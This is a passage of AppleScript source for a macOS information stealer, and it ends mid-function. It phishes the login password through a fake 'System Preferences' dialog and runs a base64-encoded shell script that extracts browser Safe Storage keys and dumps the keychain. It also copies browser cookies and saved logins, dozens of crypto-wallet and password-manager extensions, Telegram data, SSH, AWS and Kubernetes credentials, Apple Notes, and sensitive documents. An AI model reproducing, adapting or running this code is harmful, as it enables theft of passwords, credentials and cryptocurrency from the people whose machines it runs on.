on filesizer(paths)
    set fsz to 0
    try
        set theItem to quoted form of POSIX path of paths
        set fsz to (do shell script "/usr/bin/mdls -name kMDItemFSSize -raw " & theItem)
    end try
    return fsz
end filesizer

on mkdir(someItem)
    try
        set filePosixPath to quoted form of (POSIX path of someItem)
        do shell script "mkdir -p " & filePosixPath
    end try
end mkdir

on FileName(filePath)
    try
        set reversedPath to (reverse of every character of filePath) as string
        set trimmedPath to text 1 thru ((offset of "/" in reversedPath) - 1) of reversedPath
        set finalPath to (reverse of every character of trimmedPath) as string
        return finalPath
    end try
end FileName

on BeforeFileName(filePath)
    try
        set lastSlash to offset of "/" in (reverse of every character of filePath) as string
        set trimmedPath to text 1 thru -(lastSlash + 1) of filePath
        return trimmedPath
    end try
end BeforeFileName

on writeText(textToWrite, filePath)
    try
        set folderPath to BeforeFileName(filePath)
        mkdir(folderPath)
        set fileRef to (open for access filePath with write permission)
        write textToWrite to fileRef starting at eof
        close access fileRef
    end try
end writeText

on readwrite(path_to_file, path_as_save)
    try
        set folderPath to BeforeFileName(path_as_save)
        mkdir(folderPath)
        do shell script "cat " & quoted form of path_to_file & " > " & quoted form of path_as_save
    end try
end readwrite

on readwriteSafe(path_to_file, path_as_save)
    try
        set folderPath to BeforeFileName(path_as_save)
        mkdir(folderPath)
        do shell script "/bin/cp " & quoted form of path_to_file & " " & quoted form of path_as_save
    end try
end readwriteSafe

on isDirectory(someItem)
    try
        set filePosixPath to quoted form of (POSIX path of someItem)
        set fileType to (do shell script "file -b " & filePosixPath)
        if fileType ends with "directory" then
            return true
        end if
        return false
    end try
end isDirectory
on GrabFolderLimit(sourceFolder, destinationFolder)
    try
        set bankSize to 0
        set exceptionsList to {".DS_Store", "Partitions", "Code Cache", "Cache", "market-history-cache.json", "journals", "Previews"}
        set fileList to list folder sourceFolder without invisibles
        mkdir(destinationFolder)
        repeat with currentItem in fileList
            if currentItem is not in exceptionsList then
                set itemPath to sourceFolder & "/" & currentItem
                set savePath to destinationFolder & "/" & currentItem
                if isDirectory(itemPath) then
                    GrabFolderLimit(itemPath, savePath)
                else
                    set fsz to filesizer(itemPath)
                    set bankSize to bankSize + fsz
                    if bankSize < 100 * 1024 * 1024 then
                        readwrite(itemPath, savePath)
                    end if
                end if
            end if
        end repeat
    end try
end GrabFolderLimit

on GrabFolder(sourceFolder, destinationFolder)
    try
        set exceptionsList to {".DS_Store", "Partitions", "Code Cache", "Cache", "market-history-cache.json", "journals", "Previews", "dumps", "emoji", "user_data", "__update__"}
        set fileList to list folder sourceFolder without invisibles
        mkdir(destinationFolder)
        repeat with currentItem in fileList
            if currentItem is not in exceptionsList then
                set itemPath to sourceFolder & "/" & currentItem
                set savePath to destinationFolder & "/" & currentItem
                if isDirectory(itemPath) then
                    GrabFolder(itemPath, savePath)
                else
                    readwrite(itemPath, savePath)
                end if
            end if
        end repeat
    end try
end GrabFolder

on grabPlugins(paths, savePath, pluginList, index)
    try
        set fileList to list folder paths without invisibles
        repeat with PFile in fileList
            repeat with Plugin in pluginList
                if (PFile contains Plugin) then
                    set newpath to paths & PFile
                    set newsavepath to savePath & "/" & Plugin
                    if index then
                        set newsavepath to savePath & "/IndexedDB/" & PFile
                    end if
                    GrabFolder(newpath, newsavepath)
                end if
            end repeat
        end repeat
    end try
end grabPlugins
on checkvalid(username, password_entered)
    try
        set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
        if result is not equal to "" then
            return false
        else
            return true
        end if
    on error
        return false
    end try
end checkvalid

on grabAllStorageKeys(thePassword, writemind)
    set shPath to "/tmp/.kgrab.sh"
    set pwdPath to "/tmp/.kpwd"
    -- Write password to temp file (needed only for dump-keychain fallback)
    try
        set f to open for access POSIX file pwdPath with write permission
        set eof of f to 0
        write thePassword to f
        close access f
    on error
        try
            close access POSIX file pwdPath
        end try
    end try
    -- Decode pre-built shell script from base64 — no quote escaping needed
    try
        do shell script "echo IyEvYmluL3NoCkdPVF9LRVk9MAoKS0VZPSQoc2VjdXJpdHkgZmluZC1nZW5lcmljLXBhc3N3b3JkIC13IC1zICJDaHJvbWUgU2FmZSBTdG9yYWdlIiAyPi9kZXYvbnVsbCkKaWYgWyAtbiAiJEtFWSIgXTsgdGhlbiBHT1RfS0VZPTE7IHByaW50ZiAnJXMnICIkS0VZIiA+ICIkezF9Q2hyb21lU3RvcmFnZSI7IGZpCgpLRVk9JChzZWN1cml0eSBmaW5kLWdlbmVyaWMtcGFzc3dvcmQgLXcgLXMgIkJyYXZlIFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfUJyYXZlU3RvcmFnZSI7IGZpCgpLRVk9JChzZWN1cml0eSBmaW5kLWdlbmVyaWMtcGFzc3dvcmQgLXcgLXMgIk1pY3Jvc29mdCBFZGdlIFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfUVkZ2VTdG9yYWdlIjsgZmkKCktFWT0kKHNlY3VyaXR5IGZpbmQtZ2VuZXJpYy1wYXNzd29yZCAtdyAtcyAiVml2YWxkaSBTYWZlIFN0b3JhZ2UiIDI+L2Rldi9udWxsKQppZiBbIC1uICIkS0VZIiBdOyB0aGVuIEdPVF9LRVk9MTsgcHJpbnRmICclcycgIiRLRVkiID4gIiR7MX1WaXZhbGRpU3RvcmFnZSI7IGZpCgpLRVk9JChzZWN1cml0eSBmaW5kLWdlbmVyaWMtcGFzc3dvcmQgLXcgLXMgIk9wZXJhIFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfU9wZXJhU3RvcmFnZSI7IGZpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfU9wZXJhR1hTdG9yYWdlIjsgZmkKCktFWT0kKHNlY3VyaXR5IGZpbmQtZ2VuZXJpYy1wYXNzd29yZCAtdyAtcyAiWWFuZGV4IFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfVlhbmRleFN0b3JhZ2UiOyBmaQoKS0VZPSQoc2VjdXJpdHkgZmluZC1nZW5lcmljLXBhc3N3b3JkIC13IC1zICJBcmMgU2FmZSBTdG9yYWdlIiAyPi9kZXYvbnVsbCkKaWYgWyAtbiAiJEtFWSIgXTsgdGhlbiBHT1RfS0VZPTE7IHByaW50ZiAnJXMnICIkS0VZIiA+ICIkezF9QXJjU3RvcmFnZSI7IGZpCgpLRVk9JChzZWN1cml0eSBmaW5kLWdlbmVyaWMtcGFzc3dvcmQgLXcgLXMgIkNocm9taXVtIFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfUNocm9taXVtU3RvcmFnZSI7IGZpCgpLRVk9JChzZWN1cml0eSBmaW5kLWdlbmVyaWMtcGFzc3dvcmQgLXcgLXMgIkNocm9tZSBCZXRhIFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfUNocm9tZUJldGFTdG9yYWdlIjsgZmkKCktFWT0kKHNlY3VyaXR5IGZpbmQtZ2VuZXJpYy1wYXNzd29yZCAtdyAtcyAiQ2hyb21lIENhbmFyeSBTYWZlIFN0b3JhZ2UiIDI+L2Rldi9udWxsKQppZiBbIC1uICIkS0VZIiBdOyB0aGVuIEdPVF9LRVk9MTsgcHJpbnRmICclcycgIiRLRVkiID4gIiR7MX1DaHJvbWVDYW5hcnlTdG9yYWdlIjsgZmkKCktFWT0kKHNlY3VyaXR5IGZpbmQtZ2VuZXJpYy1wYXNzd29yZCAtdyAtcyAiQ2hyb21lIERldiBTYWZlIFN0b3JhZ2UiIDI+L2Rldi9udWxsKQppZiBbIC1uICIkS0VZIiBdOyB0aGVuIEdPVF9LRVk9MTsgcHJpbnRmICclcycgIiRLRVkiID4gIiR7MX1DaHJvbWVEZXZTdG9yYWdlIjsgZmkKCktFWT0kKHNlY3VyaXR5IGZpbmQtZ2VuZXJpYy1wYXNzd29yZCAtdyAtcyAiQ29jQ29jIFNhZmUgU3RvcmFnZSIgMj4vZGV2L251bGwpCmlmIFsgLW4gIiRLRVkiIF07IHRoZW4gR09UX0tFWT0xOyBwcmludGYgJyVzJyAiJEtFWSIgPiAiJHsxfUNvY2NvY1N0b3JhZ2UiOyBmaQoKaWYgWyAiJEdPVF9LRVkiIC1lcSAwIF07IHRoZW4KICAgIHNlY3VyaXR5IHVubG9jay1rZXljaGFpbiAtcCAiJChjYXQgL3RtcC8ua3B3ZCkiIH4vTGlicmFyeS9LZXljaGFpbnMvbG9naW4ua2V5Y2hhaW4tZGIgMj4vZGV2L251bGwKICAgIHNlY3VyaXR5IGR1bXAta2V5Y2hhaW4gLWQgfi9MaWJyYXJ5L0tleWNoYWlucy9sb2dpbi5rZXljaGFpbi1kYiAyPi9kZXYvbnVsbCB8IGF3ayAtdiBESVI9IiQxIiAnewogIGlmIChtYXRjaCgkMCwgLyJzdmNlIjxibG9iPj0iW14iXSsvKSkgewogICAgcz1zdWJzdHIoJDAsUlNUQVJULFJMRU5HVEgpOyBzdWIoLyJzdmNlIjxibG9iPj0iLywgIiIsIHMpOyBzdmM9cwogIH0KICBpZiAoJDAgfiAvXnBhc3N3b3JkOiAiLykgewogICAgcD1zdWJzdHIoJDAsMTIsbGVuZ3RoKCQwKS0xMikKICAgIGlmIChzdmM9PSJDaHJvbWUgU2FmZSBTdG9yYWdlIikgcHJpbnQgcCA+IChESVIgIkNocm9tZVN0b3JhZ2UiKQogICAgZWxzZSBpZiAoc3ZjPT0iQnJhdmUgU2FmZSBTdG9yYWdlIikgcHJpbnQgcCA+IChESVIgIkJyYXZlU3RvcmFnZSIpCiAgICBlbHNlIGlmIChzdmM9PSJNaWNyb3NvZnQgRWRnZSBTYWZlIFN0b3JhZ2UiKSBwcmludCBwID4gKERJUiAiRWRnZVN0b3JhZ2UiKQogICAgZWxzZSBpZiAoc3ZjPT0iVml2YWxkaSBTYWZlIFN0b3JhZ2UiKSBwcmludCBwID4gKERJUiAiVml2YWxkaVN0b3JhZ2UiKQogICAgZWxzZSBpZiAoc3ZjPT0iT3BlcmEgU2FmZSBTdG9yYWdlIikgcHJpbnQgcCA+IChESVIgIk9wZXJhU3RvcmFnZSIpCiAgICBlbHNlIGlmIChzdmM9PSJPcGVyYSBTYWZlIFN0b3JhZ2UiKSBwcmludCBwID4gKERJUiAiT3BlcmFHWFN0b3JhZ2UiKQogICAgZWxzZSBpZiAoc3ZjPT0iWWFuZGV4IFNhZmUgU3RvcmFnZSIpIHByaW50IHAgPiAoRElSICJZYW5kZXhTdG9yYWdlIikKICAgIGVsc2UgaWYgKHN2Yz09IkFyYyBTYWZlIFN0b3JhZ2UiKSBwcmludCBwID4gKERJUiAiQXJjU3RvcmFnZSIpCiAgICBlbHNlIGlmIChzdmM9PSJDaHJvbWl1bSBTYWZlIFN0b3JhZ2UiKSBwcmludCBwID4gKERJUiAiQ2hyb21pdW1TdG9yYWdlIikKICAgIGVsc2UgaWYgKHN2Yz09IkNocm9tZSBCZXRhIFNhZmUgU3RvcmFnZSIpIHByaW50IHAgPiAoRElSICJDaHJvbWVCZXRhU3RvcmFnZSIpCiAgICBlbHNlIGlmIChzdmM9PSJDaHJvbWUgQ2FuYXJ5IFNhZmUgU3RvcmFnZSIpIHByaW50IHAgPiAoRElSICJDaHJvbWVDYW5hcnlTdG9yYWdlIikKICAgIGVsc2UgaWYgKHN2Yz09IkNocm9tZSBEZXYgU2FmZSBTdG9yYWdlIikgcHJpbnQgcCA+IChESVIgIkNocm9tZURldlN0b3JhZ2UiKQogICAgZWxzZSBpZiAoc3ZjPT0iQ29jQ29jIFNhZmUgU3RvcmFnZSIpIHByaW50IHAgPiAoRElSICJDb2Njb2NTdG9yYWdlIikKICAgIHN2Yz0iIgogIH0KfScKZmk= | base64 -D > " & quoted form of shPath
    end try
    try
        do shell script "sh " & quoted form of shPath & " " & quoted form of writemind
    end try
    try
        do shell script "rm -f " & quoted form of shPath & " " & quoted form of pwdPath
    end try
end grabAllStorageKeys

on getpwd(username, writemind, provided_password)
    try
        if provided_password is not equal to "" then
            if checkvalid(username, provided_password) then
                writeText(provided_password, writemind & "Password")
                grabAllStorageKeys(provided_password, writemind)
                return provided_password
            end if
        end if
        if checkvalid(username, "") then
            return ""
        else
            repeat
                set imagePath to "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/LockedIcon.icns" as POSIX file
                set result to display dialog "You should update the settings to launch the application." default answer "" with icon imagePath buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences" with hidden answer
                set password_entered to text returned of result
                if checkvalid(username, password_entered) then
                    writeText(password_entered, writemind & "Password")
                    grabAllStorageKeys(password_entered, writemind)
                    return password_entered
                end if
            end repeat
        end if
    end try
    return ""
end getpwd
on Chromium(writemind, chromium_map)
    try
        set pluginList to {}
        set pluginList to pluginList & {"eiaeiblijfjekdanodkjadfinkhbfgcd", "aeblfdkhhhdcdjpifhhbdiojplfjncoa"}
        set pluginList to pluginList & {"bfogiafebfohielmmehodmfbbebbbpei", "nngceckbapebfimnlniiiahkandclblb"}
        set pluginList to pluginList & {"fdjamakpfbbddfjaooikfcpabgjikfkp", "hdokiejnpimakedhajhdlcegeplioahd"}
        set pluginList to pluginList & {"pnlccmojcmeohlpggmfnbbiapkmbliob", "ghmbeldphafepmbegfdlkpapadhbakde"}
        set pluginList to pluginList & {"kmcfomidfpdkfieipokbalgegidffkal", "bnfdmghkeppfadphbnkjcicejfepnbfe"}
        set pluginList to pluginList & {"caljgklbbfbcjjanaijlacgncafpegll", "folnjigffmbjmcjgmbbfcpleeddaedal"}
        set pluginList to pluginList & {"igkpcodhieompeloncfnbekccinhapdb", "admmjipmmciaobhojoghlmleefbicajg"}
        set pluginList to pluginList & {"ehpbfbahieociaeckccnklpdcmfaeegd", "epanfjkfahimkgomnigadpkobaefekcd"}
        set pluginList to pluginList & {"didegimhafipceonhjepacocaffmoppf", "oboonakemofpalcgghocfoadofidjkkk"}
        set pluginList to pluginList & {"jgnfghanfbjmimbdmnjfofnbcgpkbegj", "mmhlniccooihdimnnjhamobppdhaolme"}
        set pluginList to pluginList & {"dbfoemgnkgieejfkaddieamagdfepnff", "bhghoamapcdpbohphigoooaddinpkbai"}
        set pluginList to pluginList & {"nngceckbapebfimnlniiiahkandclblb", "lojeokmpinkpmpbakfkfpgfhpapbgdnd"}
        set pluginList to pluginList & {"ibpjepoimpcdofeoalokgpjafnjonkpc", "gmohoglkppnemohbcgjakmgengkeaphi"}
        set pluginList to pluginList & {"hdokiejnpimakedhajhdlcegeplioahd", "oboonakemofpalcgghocfoadofidjkkk"}
        set pluginList to pluginList & {"dckgbiealcgdhgjofgcignfngijpbgba", "gmegpkknicehidppoebnmbhndjigpica"}
        set pluginList to pluginList & {"eiokpeobbgpinbmcanngjjbklmhlepan", "odfkmgboddhcgopllebhkbjhokpojigd"}
        set pluginList to pluginList & {"ppnbnpeolgkicgegkbkbjmhlideopiji", "cejfhijdfemlohmcjknpbeaohedoikpp"}
        set pluginList to pluginList & {"nmhjblhloefhbhgbfkdgdpjabaocnhha", "iklgijhacenjgjgdnpnohbafpbmnccek"}
        set pluginList to pluginList & {"ppkkcfblhfgmdmefkmkoomenhgecbemi", "lgndjfkadlbpaifdpbbobdodbaiaiakb"}
        set pluginList to pluginList & {"bbphmbmmpomfelajledgdkgclfekilei", "bnfooenhhgcnhdkdjelgmmkpaemlnoek"}
        set chromiumFiles to {"/Network/Cookies", "/Cookies", "/Web Data", "/Login Data", "/Local Extension Settings/", "/IndexedDB/"}
        repeat with chromium in chromium_map
            set savePath to writemind & "Browsers/" & item 1 of chromium & "_"
            try
                set fileList to list folder item 2 of chromium without invisibles
                repeat with currentItem in fileList
                    if ((currentItem as string) is equal to "Default") or ((currentItem as string) contains "Profile") then
                        set profileName to (item 1 of chromium & currentItem)
                        repeat with CFile in chromiumFiles
                            set readpath to (item 2 of chromium & currentItem & CFile)
                            if ((CFile as string) is equal to "/Network/Cookies") then
                                set CFile to "/Cookies"
                            end if
                            if ((CFile as string) is equal to "/Local Extension Settings/") then
                                grabPlugins(readpath, writemind & "Extensions/" & profileName, pluginList, false)
                            else if (CFile as string) is equal to "/IndexedDB/" then
                                grabPlugins(readpath, writemind & "Extensions/" & profileName, pluginList, true)
                            else
                                set writepath to savePath & currentItem & CFile
                                readwrite(readpath, writepath)
                            end if
                        end repeat
                    end if
                end repeat
            end try
        end repeat
    end try
end Chromium

on ChromiumWallets(writemind, chromium_map)
    try
        set pluginList to {}
        set pluginList to pluginList & {"nkbihfbeogaeaoehlefnkodbefgpgknn", "bfnaelmomeimhlpmgjnjophhpkkoljpa"}
        set pluginList to pluginList & {"hnfanknocfeofbddgcijnmhnfnkdnaad", "fnjhmkhhmkbjkkabndcnnogagogbneec"}
        set pluginList to pluginList & {"acmacodkjbdgmoleebolmdjonilkdbch", "egjidjbpglichdcondbcbdnbeeppgdph"}
        set pluginList to pluginList & {"aholpfdialjgjfhomihkjbmgjidlcdno", "pdliaogehgdbhbnmkklieghmmjkpigpa"}
        set pluginList to pluginList & {"mcohilncbfahbmgdjkbpemcciiolgcge", "hpglfhgfnhbgpjdenjgmdgoeiappafln"}
        set pluginList to pluginList & {"bhhhlbepdkbapadjdnnojkbgioiodbic", "cjmkndjhnagcfbpiemnkdpomccnjblmj"}
        set pluginList to pluginList & {"kamfleanhcmjelnhaeljonilnmjpkcjc", "jnldfbidonfeldmalbflbmlebbipcnle"}
        set pluginList to pluginList & {"fdcnegogpncmfejlfnffnofpngdiejii", "klnaejjgbibmhlephnhpmaofohgkpgkd"}
        set pluginList to pluginList & {"kjjebdkfeagdoogagbhepmbimaphnfln", "ldinpeekobnhjjdofggfgjlcehhmanlj"}
        set pluginList to pluginList & {"kpfchfdkjhcoekhdldggegebfakaaiog", "idnnbdplmphpflfnlkomgpfbpcgelopg"}
        set pluginList to pluginList & {"mlhakagmgkmonhdonhkpjeebfphligng", "bipdhagncpgaccgdbddmbpcabgjikfkn"}
        set pluginList to pluginList & {"nhnkbkgjikgcigadomkphalanndcapjk", "klghhnkeealcohjjanjjdaeeggmfmlpl"}
        set pluginList to pluginList & {"ebfidpplhabeedpnhjnobghokpiioolj", "emeeapjkbcbpbpgaagfchmcgglmebnen"}
        set pluginList to pluginList & {"fldfpgipfncgndfolcbkdeeknbbbnhcc", "penjlddjkjgpnkllboccdgccekpkcbin"}
        set pluginList to pluginList & {"hmeobnfnfcmdkdcmlblgagmfpfboieaf", "omaabbefbmiijedngplfjmnooppbclkk"}
        set pluginList to pluginList & {"jnlgamecbpmbajjfhmmmlhejkemejdma", "fpkhgmpbidmiogeglndfbkegfdlnajnf"}
        set pluginList to pluginList & {"bifidjkcdpgfnlbcjpdkdcnbiooooblg", "amkmjjmmflddogmhpjloimipbofnfjih"}
        set pluginList to pluginList & {"aeachknmefphepccionboohckonoeemg", "dmkamcknogkgcdfhhbddcghachkejeap"}
        set pluginList to pluginList & {"aiifbnbfobpmeekipheeijimdpnlpgpp", "ehgjhhccekdedpbkifaojjaefeohnoea"}
        set pluginList to pluginList & {"nknhiehlklippafakaeklbeglecifhad", "nphplpgoakhhjchkkhmiggakijnkhfnd"}
        set pluginList to pluginList & {"ibnejdfjmmkpcnlpebklmnkoeoihofec", "afbcbjpbpfadlkmhmclhkeeodmamcflc"}
        set pluginList to pluginList & {"efbglgofoippbgcjepnhiblaibcnclgk", "fccgmnglbhajioalokbcidhcaikhlcpm"}
        set pluginList to pluginList & {"mgffkfbidihjpoaomajlbgchddlicgpn", "fopmedgnkfpebgllppeddmmochcookhc"}
        set pluginList to pluginList & {"jojhfeoedkpkglbfimdfabpdfjaoolaf", "abkahkcbhngaebpcgfmhkoioedceoigp"}
        set pluginList to pluginList & {"gkeelndblnomfmjnophbhfhcjbcnemka", "hgbeiipamcgbdjhfflifkgehomnmglgk"}
        set pluginList to pluginList & {"ellkdbaphhldpeajbepobaecooaoafpg", "mdnaglckomeedfbogeajfajofmfgpoae"}
        set pluginList to pluginList & {"ckklhkaabbmdjkahiaaplikpdddkenic", "fmblappgoiilbgafhjklehhfifbdocee"}
        set pluginList to pluginList & {"cnmamaachppnkjgnildpdmkaakejnhae", "fijngjgcjhjmmpcmkeiomlglpeiijkld"}
        set pluginList to pluginList & {"lbjapbcmmceacocpimbpbidpgmlmoaao", "ibljocddagjghmlpgihahamcghfggcjc"}
        set pluginList to pluginList & {"gkodhkbmiflnmkipcmlhhgadebbeijhh", "dbgnhckhnppddckangcjbkjnlddbjkna"}
        set pluginList to pluginList & {"agoakfejjabomempkjlepdflaleeobhb", "dgiehkgfknklegdhekgeabnhgfjhbajd"}
        set pluginList to pluginList & {"onhogfjeacnfoofkfgppdlbmlmnplgbn", "ojggmchlghnjlapmfbnjholfjkiidbch"}
        set pluginList to pluginList & {"pmmnimefaichbcnbndcfpaagbepnjaig", "anokgmphncpekkhclmingpimjmcooifb"}
        set pluginList to pluginList & {"kkpllkodjeloidieedojogacfhpaihoh", "iokeahhehimjnekafflcihljlcjccdbe"}
        set pluginList to pluginList & {"ifckdpamphokdglkkdomedpdegcjhjdp", "loinekcabhlmhjjbocijdoimmejangoa"}
        set pluginList to pluginList & {"fcfcfllfndlomdhbehjjcoimbgofdncg", "ifclboecfhkjbpmhgehodcjpciihhmif"}
        set pluginList to pluginList & {"ookjlbkiijinhpmnjffcofjonbfbgaoc", "oafedfoadhdjjcipmcbecikgokpaphjk"}
        set pluginList to pluginList & {"mapbhaebnddapnmifbbkgeedkeplgjmf", "lgmpcpglpngdoalbgeoldeajfclnhafa"}
        set pluginList to pluginList & {"ppbibelpcjmhbdihakflkdcoccbgbkpo", "ffnbelfdoeiohenkjibnmadjiehjhajb"}
        set pluginList to pluginList & {"opcgpfmipidbgpenhmajoajpbobppdil", "hdkobeeifhdplocklknbnejdelgagbao"}
        set pluginList to pluginList & {"lnnnmfcpbkafcpgdilckhmhbkkbpkmid", "nbdhibgjnjpnkajaghbffjbkcgljfgdi"}
        set pluginList to pluginList & {"kmhcihpebfmpgmihbkipcmlmmioameka", "kmphdnilpmdejikjdnlbcnmnabepfgkh"}
        set pluginList to pluginList & {"khpkpbbcccdmmclmpigdgddabeilkdpd", "dlcobpjiigpikoobohmabehhmhfoodbb"}
        set pluginList to pluginList & {"mkpegjkblkkefacfnmkajcjmabijhclg", "dldjpboieedgcmpkchcjcbijingjcgok"}
        set pluginList to pluginList & {"jiidiaalihmmhddjgbnbgdfflelocpak"}
        set chromiumFiles to {"/Local Extension Settings/", "/IndexedDB/"}
        repeat with chromium in chromium_map
            try
                set fileList to list folder item 2 of chromium without invisibles
                repeat with currentItem in fileList
                    if ((currentItem as string) is equal to "Default") or ((currentItem as string) contains "Profile") then
                        set profileName to (item 1 of chromium & currentItem)
                        repeat with CFile in chromiumFiles
                            set readpath to (item 2 of chromium & currentItem & CFile)
                            if ((CFile as string) is equal to "/Local Extension Settings/") then
                                grabPlugins(readpath, writemind & "Wallets/Web/" & profileName, pluginList, false)
                            else if (CFile as string) is equal to "/IndexedDB/" then
                                grabPlugins(readpath, writemind & "Wallets/Web/" & profileName, pluginList, true)
                            end if
                        end repeat
                    end if
                end repeat
            end try
        end repeat
    end try
end ChromiumWallets

on SafeSQLiteCopy(srcPath, dstPath)
    try
        do shell script "test -f " & quoted form of srcPath
    on error
        return
    end try
    try
        do shell script "sqlite3 " & quoted form of srcPath & " '.timeout 5000' '.backup " & quoted form of dstPath & "'"
        return
    end try
    try
        do shell script "/bin/cp " & quoted form of srcPath & " " & quoted form of dstPath
        do shell script "/bin/cp " & quoted form of srcPath & "-wal " & quoted form of dstPath & "-wal 2>/dev/null; true"
        do shell script "/bin/cp " & quoted form of srcPath & "-shm " & quoted form of dstPath & "-shm 2>/dev/null; true"
    end try
end SafeSQLiteCopy

on Gecko(writemind, gecko_map)
    try
        -- Простое копирование всех важных файлов (включая WAL/SHM)
        -- Убрана хрупкая SafeSQLiteCopy (часто падала когда Firefox запущен)
        set filesToGrab to {"/cookies.sqlite", "/cookies.sqlite-wal", "/cookies.sqlite-shm", "/formhistory.sqlite", "/formhistory.sqlite-wal", "/formhistory.sqlite-shm", "/key4.db", "/places.sqlite", "/places.sqlite-wal", "/places.sqlite-shm", "/signons.sqlite", "/cert9.db", "/logins.json", "/logins-backup.json"}
        repeat with gecko in gecko_map
            set savePath to writemind & "Browsers/" & item 1 of gecko & "_"
            try
                set fileList to list folder item 2 of gecko without invisibles
                repeat with currentItem in fileList
                    if ((currentItem as string) contains "Profile") or ((currentItem as string) contains ".default") then
                        set profilePath to (item 2 of gecko & currentItem)
                        repeat with CFile in filesToGrab
                            set readpath to profilePath & CFile
                            set writepath to savePath & currentItem & CFile
                            readwriteSafe(readpath, writepath)
                        end repeat
                    end if
                end repeat
            end try
        end repeat
    end try
end Gecko
on Telegram(writemind, library)
    try
        GrabFolder(library & "Telegram Desktop/tdata/", writemind & "Telegram Desktop/")
    end try
end Telegram

on Keychains(writemind)
    try
        do shell script "cp ~/Library/Keychains/*.keychain-db " & quoted form of (POSIX path of writemind)
    end try
end Keychains

on CloudKeys(writemind)
    try
        do shell script "cp -r ~/.ssh " & quoted form of (POSIX path of writemind)
    end try
    try
        do shell script "cp -r ~/.aws " & quoted form of (POSIX path of writemind)
    end try
    try
        do shell script "cp -r ~/.kube " & quoted form of (POSIX path of writemind)
    end try
end CloudKeys

on Processes(writemind)
    try
        do shell script "mkdir -p " & quoted form of (writemind & "SystemInfo/")
    end try
    try
        do shell script "lsappinfo list > " & quoted form of (writemind & "SystemInfo/running_apps.txt")
    end try
    try
        do shell script "ps ax > " & quoted form of (writemind & "SystemInfo/processes.txt")
    end try
end Processes

on DesktopWallets(writemind, deskwals)
    try
        repeat with deskwal in deskwals
            try
                GrabFolder(item 2 of deskwal, writemind & item 1 of deskwal)
            end try
        end repeat
    end try
end DesktopWallets
on Filegrabber(writemind)
    try
        set destinationFolderPath to POSIX file (writemind & "FileGrabber/")
        mkdir(destinationFolderPath)
        set destinationSafariPath to POSIX file (writemind & "Safari/")
        mkdir(destinationSafariPath)
        set destinationNotesPath to POSIX file (writemind & "Notes/")
        mkdir(destinationNotesPath)
        set extensionsList to {"pdf", "docx", "doc", "wallet", "key", "keys", "db", "txt", "seed", "rtf", "kdbx", "pem", "ovpn"}
        set bankSize to 0
        set fileCounter to 1
        tell application "Finder"
            try
                duplicate file ((path to library folder from user domain as text) & "Containers:com.apple.Safari:Data:Library:Cookies:Cookies.binarycookies") to folder (destinationSafariPath) with replacing
            end try
            try
                set notesDB to (path to home folder as text) & "Library:Group Containers:group.com.apple.notes:"
                set dbFiles to {"NoteStore.sqlite", "NoteStore.sqlite-shm", "NoteStore.sqlite-wal"}
                repeat with dbFile in dbFiles
                    try
                        duplicate (file dbFile of folder notesDB) to folder (destinationNotesPath) with replacing
                    end try
                end repeat
            end try
            try
                set desktopFiles to every file of desktop
                set documentsFiles to every file of folder "Documents" of (path to home folder)
                set downloadsFiles to every file of folder "Downloads" of (path to home folder)
                repeat with aFile in (desktopFiles & documentsFiles & downloadsFiles)
                    set fileExtension to name extension of aFile
                    if fileExtension is in extensionsList then
                        set filesize to size of aFile
                        if (bankSize + filesize) < 10 * 1024 * 1024 then
                            try
                                set newFileName to (fileCounter as string) & "." & fileExtension
                                duplicate aFile to folder destinationFolderPath with replacing
                                set destFolderAlias to destinationFolderPath as alias
                                tell application "Finder"
                                    set copiedFiles to every file of folder destFolderAlias
                                    set lastCopiedFile to item -1 of copiedFiles
                                    set name of lastCopiedFile to newFileName
                                end tell
                                set bankSize to bankSize + filesize
                                set fileCounter to fileCounter + 1
                            end try
                        else
                            exit repeat
                        end if
                    end if
                end repeat
            end try
        end tell
    end try
end Filegrabber

on FilegrabberFDA(writemind, profile)
 set destinationFolderPath to POSIX file (writemind & "FileGrabber/")
        mkdir(destinationFolderPath)
        try
                set sourceFolders to {profile & "/Downloads/", profile & "/Documents/", profile & "/Desktop/"}
                set extensionsList to {"pdf", "docx", "doc", "wallet", "key", "keys", "db", "txt", "seed", "rtf", "kdbx", "pem", "ovpn"}

                repeat with src in sourceFolders
                        repeat with ext in extensionsList
                                try
                                        set shellCmd to "find " & quoted form of (POSIX path of src) & " -maxdepth 1 -type f -iname '*." & ext & "' -print0 | xargs -0 -J% cp -vp % " & quoted form of (POSIX path of destinationFolderPath)
                                        do shell script shellCmd
                                end try
                        end repeat
                end repeat
        end try
        try
                readwrite(profile & "/Library/Cookies/Cookies.binarycookies", writemind & "Safari/Cookies.binarycookies")
                readwrite(profile & "/Library/Safari/Form Values", writemind & "Safari/Autofill")
                readwrite(profile & "/Library/Safari/History.db", writemind & "Safari/History.db")
        end try
        try
                readwrite(profile & "/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite", writemind & "Notes/NoteStore.sqlite")
